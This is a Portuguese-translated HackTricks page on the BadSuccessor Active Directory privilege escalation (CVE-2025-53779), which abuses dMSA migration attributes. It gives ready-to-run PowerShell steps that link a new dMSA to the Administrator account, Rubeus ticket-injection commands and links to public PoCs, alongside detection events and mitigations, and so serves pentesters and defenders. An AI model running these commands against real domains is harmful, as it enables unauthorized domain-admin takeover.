# <span class="translation-source-anchor" id="badsuccessor-privilege-escalation-via-delegated-msa-migration-abuse"></span>BadSuccessor: escalonamento de privilégios por abuso da migração de dMSA delegada

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>Visão geral

As contas de serviço gerenciadas delegadas (**dMSA**) são a próxima geração das **gMSA** , disponibilizadas no Windows Server 2025.  Um fluxo de migração legítimo permite que os administradores substituam uma conta *antiga* (de usuário, computador ou serviço) por uma dMSA, preservando as permissões de forma transparente.  O fluxo é exposto por cmdlets do PowerShell, como `Start-ADServiceAccountMigration` e `Complete-ADServiceAccountMigration`, e depende de dois atributos LDAP do **objeto dMSA**:

* **`msDS-ManagedAccountPrecededByLink`** – *link DN* para a conta substituída (antiga).
* **`msDS-DelegatedMSAState`**       – estado da migração (`0` = nenhuma, `1` = em andamento, `2` = *concluída*).<sup>[[1]](#references)</sup>

Se um invasor puder criar **qualquer** dMSA dentro de uma OU e manipular diretamente esses 2 atributos, o LSASS e o KDC tratarão a dMSA como *sucessora* da conta vinculada.  Quando o invasor se autentica posteriormente como a dMSA, **herda todos os privilégios da conta vinculada** – até mesmo **Administrador do Domínio** , se a conta de Administrador estiver vinculada.<sup>[[1]](#references)</sup>

A Unit 42 cunhou o nome **BadSuccessor** para essa técnica em 2025. Mais tarde, a Microsoft atribuiu a ela o identificador **CVE-2025-53779** e lançou uma atualização de segurança em **agosto de 2025**. A técnica continua relevante em ambientes com Windows Server 2025 sem correções e em auditorias de delegações perigosas em OU.<sup>[[1]](#references)[[2]](#references)[[6]](#references)</sup>

Em controladores de domínio corrigidos, uma [migração de dMSA nos dois sentidos](acl-persistence-abuse/BadSuccessor.md#bettersuccessor-after-the-kdc-patch) ainda pode expor uma conta-alvo quando o invasor também pode gravar nos atributos de migração dessa conta. Isso é mais restrito do que o ataque original, que podia atingir qualquer alvo.

### <span class="translation-source-anchor" id="attack-prerequisites"></span>Pré-requisitos do ataque

1. Uma conta que tem *permissão* para criar objetos dentro de **uma Unidade Organizacional (OU)** *e* possui pelo menos um dos seguintes:
   * `Create Child` → classe de objeto **`msDS-DelegatedManagedServiceAccount`**
   * `Create Child` → **`All Objects`** (criação genérica)
2. Conectividade de rede com LDAP e Kerberos (cenário padrão de domínio associado / ataque remoto).<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="enumerating-vulnerable-ous"></span>Enumeração de OUs vulneráveis

A Unit 42 lançou um script auxiliar do PowerShell que analisa os descritores de segurança de cada OU e destaca as ACEs necessárias:<sup>[[1]](#references)</sup>

```powershell
Get-BadSuccessorOUPermissions.ps1 -Domain contoso.local
```

Nos bastidores, o script executa uma pesquisa LDAP paginada por `(objectClass=organizationalUnit)` e verifica cada `nTSecurityDescriptor` em busca de

* `ADS_RIGHT_DS_CREATE_CHILD` (0x0001)
* `Active Directory Schema ID: 31ed51fa-77b1-4175-884a-5c6f3f6f34e8` (classe de objeto *msDS-DelegatedManagedServiceAccount*)

## <span class="translation-source-anchor" id="exploitation-steps"></span>Etapas de exploração

Depois que uma OU gravável é identificada, o ataque está a apenas 3 gravações LDAP de distância:<sup>[[1]](#references)</sup>

```powershell
# 1. Create a new delegated MSA inside the delegated OU
New-ADServiceAccount -Name attacker_dMSA \
                     -DNSHostName host.contoso.local \
                     -Path "OU=DelegatedOU,DC=contoso,DC=com"

# 2. Point the dMSA to the target account (e.g. Domain Admin)
Set-ADServiceAccount attacker_dMSA -Add \
    @{msDS-ManagedAccountPrecededByLink="CN=Administrator,CN=Users,DC=contoso,DC=com"}

# 3. Mark the migration as *completed*
Set-ADServiceAccount attacker_dMSA -Replace @{msDS-DelegatedMSAState=2}
```

Após a replicação, o invasor pode simplesmente **fazer logon** como `attacker_dMSA$` ou solicitar um TGT Kerberos – o Windows criará o token da conta *substituída* .<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="automation"></span>Automação

Várias PoCs públicas abrangem todo o fluxo de trabalho, incluindo a recuperação de senhas e o gerenciamento de tickets:

* SharpSuccessor (C#) – [https://github.com/logangoins/SharpSuccessor](https://github.com/logangoins/SharpSuccessor)<sup>[[3]](#references)</sup>
* BadSuccessor.ps1 (PowerShell) – [https://github.com/LuemmelSec/Pentest-Tools-Collection/blob/main/tools/ActiveDirectory/BadSuccessor.ps1](https://github.com/LuemmelSec/Pentest-Tools-Collection/blob/main/tools/ActiveDirectory/BadSuccessor.ps1)<sup>[[4]](#references)</sup>
* Módulo do NetExec – `badsuccessor` (Python) – [https://github.com/Pennyw0rth/NetExec](https://github.com/Pennyw0rth/NetExec)<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="post-exploitation"></span>Pós-exploração

```powershell
# Request a TGT for the dMSA and inject it (Rubeus)
Rubeus asktgt /user:attacker_dMSA$ /password:<ClearTextPwd> /domain:contoso.local
Rubeus ptt /ticket:<Base64TGT>

# Access Domain Admin resources
dir \\DC01\C$
```

## <span class="translation-source-anchor" id="detection--hunting"></span>Detecção e busca de ameaças

Ative a **auditoria de objetos** em OUs e monitore os seguintes eventos de segurança do Windows:<sup>[[1]](#references)[[2]](#references)</sup>

* **5137** – Criação do objeto **dMSA**
* **5136** – Modificação de **`msDS-ManagedAccountPrecededByLink`**
* **4662** – Alterações em atributos específicos
  * GUID `2f5c138a-bd38-4016-88b4-0ec87cbb4919` → `msDS-DelegatedMSAState`
  * GUID `a0945b2b-57a2-43bd-b327-4d112a4e8bd1` → `msDS-ManagedAccountPrecededByLink`
* **2946** – Emissão de TGT para a dMSA

Correlacionar `4662` (modificação de atributo), `4741` (criação de uma conta de computador/serviço) e `4624` (logon subsequente) permite identificar rapidamente atividades do BadSuccessor. Soluções XDR, como o **XSIAM** , incluem consultas prontas para uso (consulte as referências).<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="mitigation"></span>Mitigação

* Aplique a atualização de segurança da Microsoft para **CVE-2025-53779** e verifique o nível de atualização de cada controlador de domínio do Windows Server 2025.<sup>[[6]](#references)</sup>
* Aplique o princípio do **privilégio mínimo** – delegue o gerenciamento de *contas de serviço* somente a funções confiáveis.
* Remova `Create Child` / `msDS-DelegatedManagedServiceAccount` das OUs que não precisem explicitamente dessa permissão.
* Monitore os IDs de evento listados acima e gere alertas quando identidades *fora do Tier 0* criarem ou editarem dMSAs.

## <span class="translation-source-anchor" id="see-also"></span>Veja também


{{#ref}}
golden-dmsa-gmsa.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>Referências

- [1] [BadSuccessor: abuso de dMSA para escalonar privilégios no Active Directory – Akamai](https://www.akamai.com/blog/security-research/abusing-dmsa-for-privilege-escalation-in-active-directory)
- [2] [Unit42 – Quando boas contas dão errado: explorando contas de serviço gerenciadas delegadas](https://unit42.paloaltonetworks.com/badsuccessor-attack-vector/)
- [3] [PoC do SharpSuccessor](https://github.com/logangoins/SharpSuccessor)
- [4] [BadSuccessor.ps1 – Coleção de ferramentas de pentest](https://github.com/LuemmelSec/Pentest-Tools-Collection/blob/main/tools/ActiveDirectory/BadSuccessor.ps1)
- [5] [Módulo BadSuccessor do NetExec](https://github.com/Pennyw0rth/NetExec/blob/main/nxc/modules/badsuccessor.py)
- [6] [Centro de Resposta de Segurança da Microsoft – CVE-2025-53779](https://msrc.microsoft.com/update-guide/vulnerability/CVE-2025-53779)

{{#include ../../banners/hacktricks-training.md}}
